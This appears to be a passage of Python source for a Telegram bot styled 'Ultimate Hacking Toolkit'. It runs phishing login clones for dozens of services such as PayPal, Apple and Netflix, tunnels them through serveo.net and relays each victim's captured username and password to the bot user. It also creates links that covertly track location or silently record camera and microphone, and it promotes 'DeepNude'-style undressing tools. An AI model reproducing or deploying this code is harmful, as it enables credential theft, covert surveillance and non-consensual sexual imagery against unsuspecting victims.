    "linkedin": "usernames.txt",
    "protonmail": "usernames.txt",
    "wordpress": "usernames.txt",
    "microsoft": "usernames.txt",
    "instafollowers": "usernames.txt",
    "pinterest": "usernames.txt",
    "apple": "usernames.txt",
    "verizon": "usernames.txt",
    "dropbox": "usernames.txt",
    "adobe": "usernames.txt",
    "shopify": "usernames.txt",
    "messenger": "usernames.txt",
    "gitlab": "usernames.txt",
    "twitch": "usernames.txt",
    "myspace": "usernames.txt",
    "badoo": "usernames.txt",
    "vk": "usernames.txt",
    "yandex": "usernames.txt",
    "devianart": "usernames.txt",
    "wifi": "usernames.txt",
    "paypal": "usernames.txt",
    "steam": "usernames.txt",
    "bitcoin": "usernames.txt",
    "playstation": "usernames.txt",
    "ebay": "usernames.txt",
    "amazon": "usernames.txt",
    "icloud": "usernames.txt",
    "spotify": "usernames.txt",
    "netflix": "saved.usernames.txt",
    "stackoverflow": "usernames.txt",
    "samsung": "usernames.txt",
    "tiktok": "usernames.txt",
    "custom": "usernames.txt"
}

targets = [(name.capitalize().replace('id', 'ID'), code) for code, name in target_map.items()]

bot = telebot.TeleBot(API_TOKEN)
user_sessions = {}
user_stats = {}
investments = {}
withdrawals = {}
user_activity = {}

def init_data_files():
    if not os.path.exists(USERS_FILE):
        with open(USERS_FILE, 'w') as f:
            json.dump({}, f)
    
    if os.path.exists('user_stats.json'):
        with open('user_stats.json', 'r') as f:
            global user_stats
            user_stats = json.load(f)
    
    if os.path.exists('investments.json'):
        with open('investments.json', 'r') as f:
            global investments
            investments = json.load(f)
    
    if os.path.exists('withdrawals.json'):
        with open('withdrawals.json', 'r') as f:
            global withdrawals
            withdrawals = json.load(f)
    
    if os.path.exists('user_activity.json'):
        with open('user_activity.json', 'r') as f:
            global user_activity
            user_activity = json.load(f)

def save_data():
    with open('user_stats.json', 'w') as f:
        json.dump(user_stats, f, indent=4)
    
    with open('investments.json', 'w') as f:
        json.dump(investments, f, indent=4)
    
    with open('withdrawals.json', 'w') as f:
        json.dump(withdrawals, f, indent=4)
    
    with open('user_activity.json', 'w') as f:
        json.dump(user_activity, f, indent=4)

def save_user(user_id, username):
    if os.path.exists(USERS_FILE):
        with open(USERS_FILE, "r") as f:
            users = json.load(f)
    else:
        users = {}

    user_id_str = str(user_id)
    users[user_id_str] = username or "unknown"

    if user_id_str not in user_stats:
        user_stats[user_id_str] = {
            "phishing_links_created": 0,
            "credentials_captured": 0,
            "videos_captured": 0,
            "last_active": time.strftime("%Y-%m-%d %H:%M:%S")
        }
    
    if user_id_str not in user_activity:
        user_activity[user_id_str] = []
    
    user_activity[user_id_str].append({
        "action": "start",
        "timestamp": time.strftime("%Y-%m-%d %H:%M:%S")
    })
    
    save_data()

    with open(USERS_FILE, "w") as f:
        json.dump(users, f, indent=4)

def broadcast(image_url, message_text):
    if not os.path.exists(USERS_FILE):
        return "⚠️ No users to message."

    with open(USERS_FILE, "r") as f:
        users = json.load(f)

    success = 0
    failures = 0
    for user_id in users:
        try:
            bot.send_photo(
                chat_id=int(user_id),
                photo=image_url,
                caption=message_text
            )
            success += 1
        except Exception as e:
            logger.error(f"Failed to send to {user_id}: {e}")
            failures += 1

    return f"✅ Message sent to {success} users. Failed: {failures}"

def show_target_buttons(msg):
    markup = telebot.types.InlineKeyboardMarkup(row_width=2)
    for label, code in targets:
        markup.add(telebot.types.InlineKeyboardButton(label, callback_data=f"target_{code}"))
    
    markup.add(telebot.types.InlineKeyboardButton("🔙 Back to Main Menu", callback_data="main_menu"))
    
    bot.send_message(msg.chat.id, "👇 𝐂𝐡𝐨𝐨𝐬𝐞 𝐲𝐨𝐮𝐫 𝐩𝐡𝐢𝐬𝐡𝐢𝐧𝐠 𝐭𝐚𝐫𝐠𝐞𝐭:", reply_markup=markup)

def show_web_tools_buttons(chat_id):
    markup = telebot.types.InlineKeyboardMarkup(row_width=1)
    
    if premium_base_url:
        # Use proxy links that only work when bot is online
        markup.add(
            telebot.types.InlineKeyboardButton("🧑💻 Free Undress AI", web_app=telebot.types.WebAppInfo(url=premium_tool_links["Free Undress AI"])),
            telebot.types.InlineKeyboardButton("👗 DeepNude AI", web_app=telebot.types.WebAppInfo(url=premium_tool_links["DeepNude"])),
            telebot.types.InlineKeyboardButton("👙 Bikini video create", web_app=telebot.types.WebAppInfo(url=premium_tool_links["Bikini video create"])),
            telebot.types.InlineKeyboardButton("🔙 Back to Main Menu", callback_data="main_menu")
        )
        bot.send_message(chat_id, "🔐 Access premium tools securely:", reply_markup=markup)
    else:
        bot.send_message(chat_id, "⚠️ Premium tools are currently unavailable. Please try again later.")
        send_main_menu(chat_id, chat_id)

def cleanup_session(user_id):
    if user_id in user_sessions:
        procs = user_sessions[user_id].get('procs', [])
        for proc in procs:
            try:
                if proc and proc.poll() is None:
                    proc.terminate()
                    time.sleep(1)
                    if proc.poll() is None:
                        proc.kill()
            except Exception as e:
                logger.error(f"Error terminating process: {e}")
        del user_sessions[user_id]

def send_main_menu(chat_id, user_id):
    user_id_str = str(user_id)
    
    if user_id_str in user_stats:
        user_stats[user_id_str]["last_active"] = time.strftime("%Y-%m-%d %H:%M:%S")
        save_data()
    
    if user_id_str not in user_activity:
        user_activity[user_id_str] = []
    
    user_activity[user_id_str].append({
        "action": "main_menu",
        "timestamp": time.strftime("%Y-%m-%d %H:%M:%S")
    })
    save_data()
    
    markup = telebot.types.ReplyKeyboardMarkup(row_width=2, resize_keyboard=True)
    markup.add(
        telebot.types.KeyboardButton("🎣 Phishing Tools"),
        telebot.types.KeyboardButton("🛠️ Premium Tools"),
        telebot.types.KeyboardButton("📍 Location Tracker"),
        telebot.types.KeyboardButton("📷 Camera/Mic Capture")
    )

    bot.send_message(
        chat_id,
        "🔰 𝐖𝐞𝐥𝐜𝐨𝐦𝐞 𝐭𝐨 𝐔𝐥𝐭𝐢𝐦𝐚𝐭𝐞 𝐇𝐚𝐜𝐤𝐢𝐧𝐠 𝐓𝐨𝐨𝐥𝐤𝐢𝐭!\n\n"
        "📋 𝐌𝐚𝐢𝐧 𝐌𝐞𝐧𝐮 - 𝐂𝐡𝐨𝐨𝐬𝐞 𝐚𝐧 𝐨𝐩𝐭𝐢𝐨𝐧:",
        reply_markup=markup
    )

@bot.message_handler(commands=['start'])
def start_handler(message):
    if not safe_execute(actual_start_handler, message):
        bot.send_message(message.chat.id, "🚫 Server is busy. Please try again in a few moments.")
        return

def actual_start_handler(message):
    save_user(message.from_user.id, message.from_user.username)
    cleanup_session(message.from_user.id)
    send_main_menu(message.chat.id, message.from_user.id)

@bot.message_handler(func=lambda message: True)
def handle_keyboard_buttons(message):
    if not safe_execute(actual_handle_keyboard_buttons, message):
        bot.send_message(message.chat.id, "🚫 Server is busy. Please try again in a few moments.")
        return

def actual_handle_keyboard_buttons(message):
    if message.text == "🎣 Phishing Tools":
        show_target_buttons(message)
    elif message.text == "🛠️ Premium Tools":
        show_web_tools_buttons(message.chat.id)
    elif message.text == "📍 Location Tracker":
        handle_location_tracker(message)
    elif message.text == "📷 Camera/Mic Capture":
        handle_camera_capture(message)

def handle_location_tracker(message):
    if not safe_execute(actual_handle_location_tracker, message):
        bot.send_message(message.chat.id, "🚫 Server is busy. Please try again in a few moments.")
        return

def actual_handle_location_tracker(message):
    bot.send_message(message.chat.id, "⏳𝐆𝐞𝐧𝐞𝐫𝐚𝐭𝐢𝐧𝐠 𝐋𝐨𝐜𝐚𝐭𝐢𝐨𝐧 𝐓𝐫𝐚𝐜𝐤𝐞𝐫 𝐥𝐢𝐧𝐤...")
    
    tracker_link = start_new_location_tracker(message.from_user.id)
    
    if tracker_link:
        markup = telebot.types.InlineKeyboardMarkup()
        markup.add(telebot.types.InlineKeyboardButton("🔙 Back to Main Menu", callback_data="main_menu"))
        
        bot.send_message(
            message.chat.id,
            f"🌍 𝗟𝗼𝗰𝗮𝘁𝗶𝗼𝗻 𝗧𝗿𝗮𝗰𝗸𝗲𝗿 𝗟𝗶𝗻𝗸:\n{tracker_link}\n\n"
            "𝗦𝗲𝗻𝗱 𝘁𝗵𝗶𝘀 𝘁𝗼 𝘁𝗵𝗲 𝘃𝗶𝗰𝘁𝗶𝗺. 𝗪𝗵𝗲𝗻 𝘁𝗵𝗲𝘆 𝗼𝗽𝗲𝗻 𝗶𝘁, 𝘁𝗵𝗲𝗶𝗿 𝗹𝗼𝗰𝗮𝘁𝗶𝗼𝗻 𝘄𝗶𝗹𝗹 𝗯𝗲 𝗰𝗮𝗽𝘁𝘂𝗿𝗲𝗱 𝗮𝗻𝗱 𝘀𝗲𝗻𝘁 𝗵𝗲𝗿𝗲.",
            reply_markup=markup
        )
    else:
        bot.send_message(message.chat.id, "❌ Failed to start location tracker. Try again later.")

def handle_camera_capture(message):
    if not safe_execute(actual_handle_camera_capture, message):
        bot.send_message(message.chat.id, "🚫 Server is busy. Please try again in a few moments.")
        return

def actual_handle_camera_capture(message):
    # Combine SMS simulation and URL request in one message
    current_time = time.strftime("%H:%M")
    msg = bot.send_message(
        message.chat.id,
        f"⌛️𝗚𝗲𝗻𝗲𝗿𝗮𝘁𝗶𝗻𝗴 𝗖𝗮𝗺𝗲𝗿𝗮/𝗠𝗶𝗰 𝗰𝗮𝗽𝘁𝘂𝗿𝗲 𝗹𝗶𝗻𝗸...\n\n"
        f"𝚂𝚎𝚗𝚍𝚒𝚗𝚐 𝚂𝙼𝚂: 𝙲𝚊𝚖𝚎𝚛𝚊/𝚖𝚒𝚌 𝚌𝚊𝚙𝚝𝚞𝚛𝚎 𝚕𝚒𝚗𝚔 𝚐𝚎𝚗𝚎𝚛𝚊𝚝𝚒𝚗𝚐... {current_time}\n\n"
        "🌐 𝗘𝗻𝘁𝗲𝗿 𝘁𝗵𝗲 𝘁𝗮𝗿𝗴𝗲𝘁 𝘄𝗲𝗯𝘀𝗶𝘁𝗲 𝗨𝗥𝗟 (𝗲.𝗴., https://www.flipkart.com):\n\n"
        "𝗧𝗵𝗶𝘀 𝗶𝘀 𝘁𝗵𝗲 𝘀𝗶𝘁𝗲 𝘁𝗵𝗮𝘁 𝘄𝗶𝗹𝗹 𝘀𝗵𝗼𝘄 𝗶𝗻 𝘁𝗵𝗲 𝗶𝗳𝗿𝗮𝗺𝗲 𝘄𝗵𝗶𝗹𝗲 𝗰𝗮𝗺𝗲𝗿𝗮/𝗺𝗶𝗰 𝗶𝘀 𝗰𝗮𝗽𝘁𝘂𝗿𝗲𝗱 𝗶𝗻 𝘁𝗵𝗲 𝗯𝗮𝗰𝗸𝗴𝗿𝗼𝘂𝗻𝗱."
    )
    bot.register_next_step_handler(msg, process_camera_target)

def process_camera_target(message):
    if not safe_execute(actual_process_camera_target, message):
        bot.send_message(message.chat.id, "🚫 Server is busy. Please try again in a few moments.")
        return

def actual_process_camera_target(message):
    user_id = message.from_user.id
    target_url = message.text.strip()
    if not target_url.startswith('http'):
        target_url = 'https://' + target_url
    
    bot.send_message(
        message.chat.id,
        f"⏳ Starting Camera/Mic capture with target: {target_url}\n\n"
        "Creating stealthy recording page..."
    )
    
    capture_link = start_camera_capture(target_url, user_id)
    
    if capture_link:
        markup = telebot.types.InlineKeyboardMarkup()
        markup.add(telebot.types.InlineKeyboardButton("🔙 Back to Main Menu", callback_data="main_menu"))
        
        bot.send_message(
            message.chat.id,
            f"📹 Camera/Mic Capture Link:\n{capture_link}\n\n"
            "Send this to the victim. When they open it, their camera and mic will be recorded silently in the background.\n\n"
            "Captured videos will be sent here automatically.",
            reply_markup=markup
        )
    else:
        bot.send_message(message.chat.id, "❌ Failed to start camera capture. Try again later.")

@bot.callback_query_handler(func=lambda call: True)
def handle_callbacks(call):
    if not safe_execute(actual_handle_callbacks, call):
        try:
            bot.answer_callback_query(call.id, "Server busy, please try again.")
        except:
            pass
        return

def actual_handle_callbacks(call):
    user_id = call.from_user.id
    
    if call.data == "main_menu":
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
        cleanup_session(user_id)
        send_main_menu(call.message.chat.id, user_id)
    
    elif call.data == "phishing_tools":
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
        show_target_buttons(call.message)
    
    elif call.data == "premium_tools":
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
        show_web_tools_buttons(call.message.chat.id)
    
    elif call.data == "back_to_targets":
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
        cleanup_session(user_id)
        show_target_buttons(call.message)
    
    elif call.data.startswith("target_"):
        handle_target_selection(call, user_id)

def handle_target_selection(call, user_id):
    if not safe_execute(actual_handle_target_selection, call, user_id):
        try:
            bot.answer_callback_query(call.id, "Server busy, please try again.")
        except:
            pass
        return

def actual_handle_target_selection(call, user_id):
    target_id = call.data.split("_")[1]
    cleanup_session(user_id)
    bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
    
    website = target_map.get(target_id, "Unknown").capitalize()
    bot.send_message(call.message.chat.id, f"⏳ 𝐆𝐞𝐧𝐞𝐫𝐚𝐭𝐢𝐧𝐠 {website} 𝐩𝐡𝐢𝐬𝐡𝐢𝐧𝐠 𝐥𝐢𝐧𝐤, 𝐩𝐥𝐞𝐚𝐬𝐞 𝐰𝐚𝐢𝐭...")
    
    user_id_str = str(user_id)
    if user_id_str in user_stats:
        user_stats[user_id_str]["phishing_links_created"] += 1
        save_data()
    
    threading.Thread(target=run_blackman_logic, args=(call, user_id, target_id), daemon=True).start()

def get_free_port():
    for _ in range(30):
        port = random.randint(4000, 9000)
        with subprocess.Popen(["lsof", "-i", f":{port}"], stdout=subprocess.PIPE, stderr=subprocess.PIPE) as proc:
            out, _ = proc.communicate()
            if not out:
                return port
    raise Exception("No free port found.")

def run_serveo_tunnel(port, user_id):
    """Start serveo tunnel for phishing pages and return the URL"""
    logger.info(f"Starting serveo tunnel for port {port}")
    
    cmd = ['ssh', '-o', 'StrictHostKeyChecking=no', '-R', '80:localhost:' + str(port), 'serveo.net']
    process = subprocess.Popen(
        cmd,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
        bufsize=1,
        universal_newlines=True
    )
    
    user_sessions[user_id] = {'procs': [process], 'last_activity': time.time()}
    
    link = None
    link_regex = re.compile(r'https://[\w\-]+\.serveo\.net')
    start_time = time.time()
    timeout = 120
    debug_lines = []
    
    while time.time() - start_time < timeout:
        line = process.stdout.readline()
        if not line:
            time.sleep(0.1)
            continue
            
        debug_lines.append(line.strip())
        logger.debug(f"serveo: {line.strip()}")
        
        match = link_regex.search(line)
        if match:
            link = match.group(0)
            logger.info(f"Generated serveo link: {link}")
            break

    return link, process, debug_lines

def run_blackman_logic(call, user_id, target_id):
    website = target_map.get(target_id)
    if not website:
        bot.send_message(call.message.chat.id, "❌ Unknown target. Try another.")
        return

    site_dir = os.path.join(BLACKMAN_DIR, "sites", website)
    cred_filename = CREDENTIAL_FILES.get(website, "usernames.txt")
    creds_file = os.path.join(site_dir, cred_filename)
    
    if not os.path.exists(site_dir):
        bot.send_message(call.message.chat.id, f"❌ Site directory not found: {site_dir}")
        return

    try:
        if os.path.exists(creds_file):
            os.remove(creds_file)
        
        open(creds_file, 'a').close()
        os.chmod(creds_file, 0o777)
    except Exception as e:
        logger.error(f"Error preparing credentials file: {e}")
        bot.send_message(call.message.chat.id, f"❌ Error setting up credentials file: {e}")
        return

    port = get_free_port()
    logger.info(f"User {user_id}: Using port {port} for {website} (creds: {cred_filename})")

    php_proc = subprocess.Popen(
        ['php', '-S', f'0.0.0.0:{port}', '-t', site_dir],
        stdout=subprocess.DEVNULL, 
        stderr=subprocess.DEVNULL
    )
    time.sleep(2)

    # Use serveo instead of cloudflared
    link, serveo_proc, debug_lines = run_serveo_tunnel(port, user_id)

    if link:
        user_sessions[user_id]['procs'].append(php_proc)
        user_sessions[user_id]['last_activity'] = time.time()
        
        markup = telebot.types.InlineKeyboardMarkup()
        markup.add(telebot.types.InlineKeyboardButton("🔙 Back to Target Selection", callback_data="back_to_targets"))
        
        bot.send_message(
            call.message.chat.id,
            f"⚡️ 𝗣𝗵𝗶𝘀𝗵𝗶𝗻𝗴 𝗹𝗶𝗻𝗸 𝗳𝗼𝗿 {website.capitalize()}:\n{link}\n\n"
            "𝗦𝗲𝗻𝗱 𝘁𝗵𝗶𝘀 𝘁𝗼 𝘁𝗵𝗲 𝘃𝗶𝗰𝘁𝗶𝗺. 𝗖𝗮𝗽𝘁𝘂𝗿𝗲𝗱 𝗰𝗿𝗲𝗱𝗲𝗻𝘁𝗶𝗮𝗹𝘀 𝘄𝗶𝗹𝗹 𝗮𝗽𝗽𝗲𝗮𝗿 𝗵𝗲𝗿𝗲.",
            reply_markup=markup
        )
        
        threading.Thread(
            target=monitor_credentials_file,
            args=(creds_file, call.message, php_proc, serveo_proc, user_id),
            daemon=True
        ).start()
    else:
        error_msg = (
            f"❌ Failed to generate link for {website} after {timeout} seconds.\n"
            "Possible fixes:\n"
            "1. Check your internet connection\n"
            "2. Make sure serveo.net is accessible\n"
            "3. Restart the bot\n\n"
            "Last serveo output:\n"
        )
        error_msg += "\n".join(debug_lines[-5:]) if debug_lines else "No output captured"
        
        markup = telebot.types.InlineKeyboardMarkup()
        markup.add(telebot.types.InlineKeyboardButton("🔙 Back to Target Selection", callback_data="back_to_targets"))
        
        bot.send_message(call.message.chat.id, error_msg, reply_markup=markup)
        
        try:
            php_proc.terminate()
            if serveo_proc:
                serveo_proc.terminate()
        except Exception as e:
            logger.error(f"Cleanup error: {e}")

def monitor_credentials_file(filepath, message, php_proc, serveo_proc, user_id):
    logger.info(f"Starting monitoring for: {filepath}")
    user_id_str = str(user_id)
    
    if not os.path.exists(filepath):
        logger.warning(f"Credentials file does not exist: {filepath}")
        try:
            open(filepath, 'a').close()
            os.chmod(filepath, 0o777)
            logger.info(f"Created credentials file: {filepath}")
        except Exception as e:
            logger.error(f"Failed to create credentials file: {e}")
            bot.send_message(message.chat.id, f"⚠️ Error creating credentials file: {e}")
            return

    last_position = 0
    try:
        with open(filepath, 'r') as f:
            f.seek(0, os.SEEK_END)
            last_position = f.tell()
            
            bot.send_message(message.chat.id, f"👀 𝐌𝐨𝐧𝐢𝐭𝐨𝐫𝐢𝐧𝐠 𝐟𝐨𝐫 𝐜𝐫𝐞𝐝𝐞𝐧𝐭𝐢𝐚𝐥𝐬 𝐢𝐧 {os.path.basename(filepath)}...")
            
            while True:
                if php_proc.poll() is not None or (serveo_proc and serveo_proc.poll() is not None):
                    bot.send_message(message.chat.id, "🔴 𝐏𝐡𝐢𝐬𝐡𝐢𝐧𝐠 𝐬𝐞𝐫𝐯𝐞𝐫 𝐬𝐭𝐨𝐩𝐩𝐞𝐝. 𝐔𝐬𝐞 /start 𝐭𝐨 𝐛𝐞𝐠𝐢𝐧 𝐚𝐠𝐚𝐢𝐧.")
                    break
                    
                current_size = os.path.getsize(filepath)
                if current_size > last_position:
                    f.seek(last_position)
                    new_lines = f.readlines()
                    last_position = f.tell()
                    
                    for line in new_lines:
                        line = line.strip()
                        if line:
                            logger.info(f"New credentials captured: {line}")
                            
                            if user_id_str in user_stats:
                                user_stats[user_id_str]["credentials_captured"] += 1
                                save_data()
                            
                            if user_id_str not in user_activity:
                                user_activity[user_id_str] = []
                            
                            user_activity[user_id_str].append({
                                "action": "credentials_captured",
                                "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
                                "credentials": line
                            })
                            save_data()
                            
                            if line.startswith("Account:") and "Pass:" in line:
                                try:
                                    account_part = line.split("Account:")[1].strip()
                                    if "Pass:" in account_part:
                                        username, password_part = account_part.split("Pass:", 1)
                                        password = password_part.strip()
                                        formatted = f"🔥 *NEW CREDENTIALS* 🔥\n*Account:* `{username.strip()}`\n*Password:* `{password}`"
                                    else:
                                        formatted = f"🔥 *NEW CREDENTIALS* 🔥\n`{line}`"
                                except:
                                    formatted = f"🔥 *NEW CREDENTIALS* 🔥\n`{line}`"
                            
                            elif ":" in line:
                                parts = line.split(":", 1)
                                username = parts[0].strip()
                                password = parts[1].strip()
                                formatted = f"🔥 *NEW CREDENTIALS* 🔥\n*Username:* `{username}`\n*Password:* `{password}`"
                            
                            else:
                                formatted = f"🔥 *NEW CREDENTIALS* 🔥\n`{line}`"
                                
                            bot.send_message(message.chat.id, formatted, parse_mode='Markdown')
                time.sleep(1)
                
    except Exception as e:
        logger.error(f"Monitoring error: {e}")
        bot.send_message(message.chat.id, f"❌ Monitoring stopped due to error: {str(e)}")
    finally:
        cleanup_session(user_id)

@bot.message_handler(commands=['broadcast'])
def handle_broadcast(message):
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, "❌ Unauthorized. Only admin can use this command.")
        return
    
    parts = message.text.split(' ', 2)
    if len(parts) < 3:
        bot.reply_to(message, "❗ Usage: /broadcast <image_url> <message>")
        return
    
    image_url = parts[1]
    message_text = parts[2]
    
    bot.send_photo(message.chat.id, image_url, caption="📢 Broadcast Preview:\n" + message_text)
    
    markup = telebot.types.InlineKeyboardMarkup()
    markup.add(
        telebot.types.InlineKeyboardButton("✅ Confirm Broadcast", callback_data=f"confirm_broadcast:{image_url}:{message_text}"),
        telebot.types.InlineKeyboardButton("❌ Cancel", callback_data="cancel_broadcast")
    )
    bot.reply_to(message, "Are you sure you want to send this broadcast to all users?", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith('confirm_broadcast'))
def confirm_broadcast(call):
    _, image_url, message_text = call.data.split(':', 2)
    bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
    
    status_msg = bot.send_message(call.message.chat.id, "⏳ Sending broadcast to all users...")
    
    result = broadcast(image_url, message_text)
    bot.edit_message_text(result, call.message.chat.id, status_msg.message_id)

@bot.callback_query_handler(func=lambda call: call.data == 'cancel_broadcast')
def cancel_broadcast(call):
    bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
    bot.answer_callback_query(call.id, "Broadcast canceled.")

def print_banner():
    border = colored('#' * 68, 'blue', attrs=['bold'])
    print(border)
    print(colored(" Ultimate Hacking Toolkit ".center(68), 'white', 'on_red', attrs=['bold']))
    print(border)
    print()
    ascii_banner = pyfiglet.figlet_format("BOT ONLINE", font="standard")
    for line in ascii_banner.splitlines():
        print(colored(line.center(68), "magenta", attrs=["bold"]))
    print(border)
    print()

if __name__ == "__main__":
    os.system('clear' if os.name == 'posix' else 'cls')
    print_banner()
    init_data_files()
    
    # Start request processor thread
    request_processor_thread = threading.Thread(target=request_processor, daemon=True)
    request_processor_thread.start()
    
    # Start resource monitor thread
    resource_monitor_thread = threading.Thread(target=monitor_system_resources, daemon=True)
    resource_monitor_thread.start()
    
    # Start premium tools proxy
    premium_status = start_premium_tools_proxy()
    if premium_status:
        logger.info("Premium tools proxy started successfully")
    else:
        logger.error("Failed to start premium tools proxy")
    
    logger.info("Bot is running with all tools and performance enhancements!")
    logger.info(f"Max concurrent users: {MAX_CONCURRENT_USERS}")
    logger.info(f"Request queue size: {REQUEST_QUEUE_SIZE}")
    logger.info(f"Rate limit: {MAX_REQUESTS_PER_MINUTE} requests per minute")
    
    # Start bot with auto-restart
    auto_restart_bot()
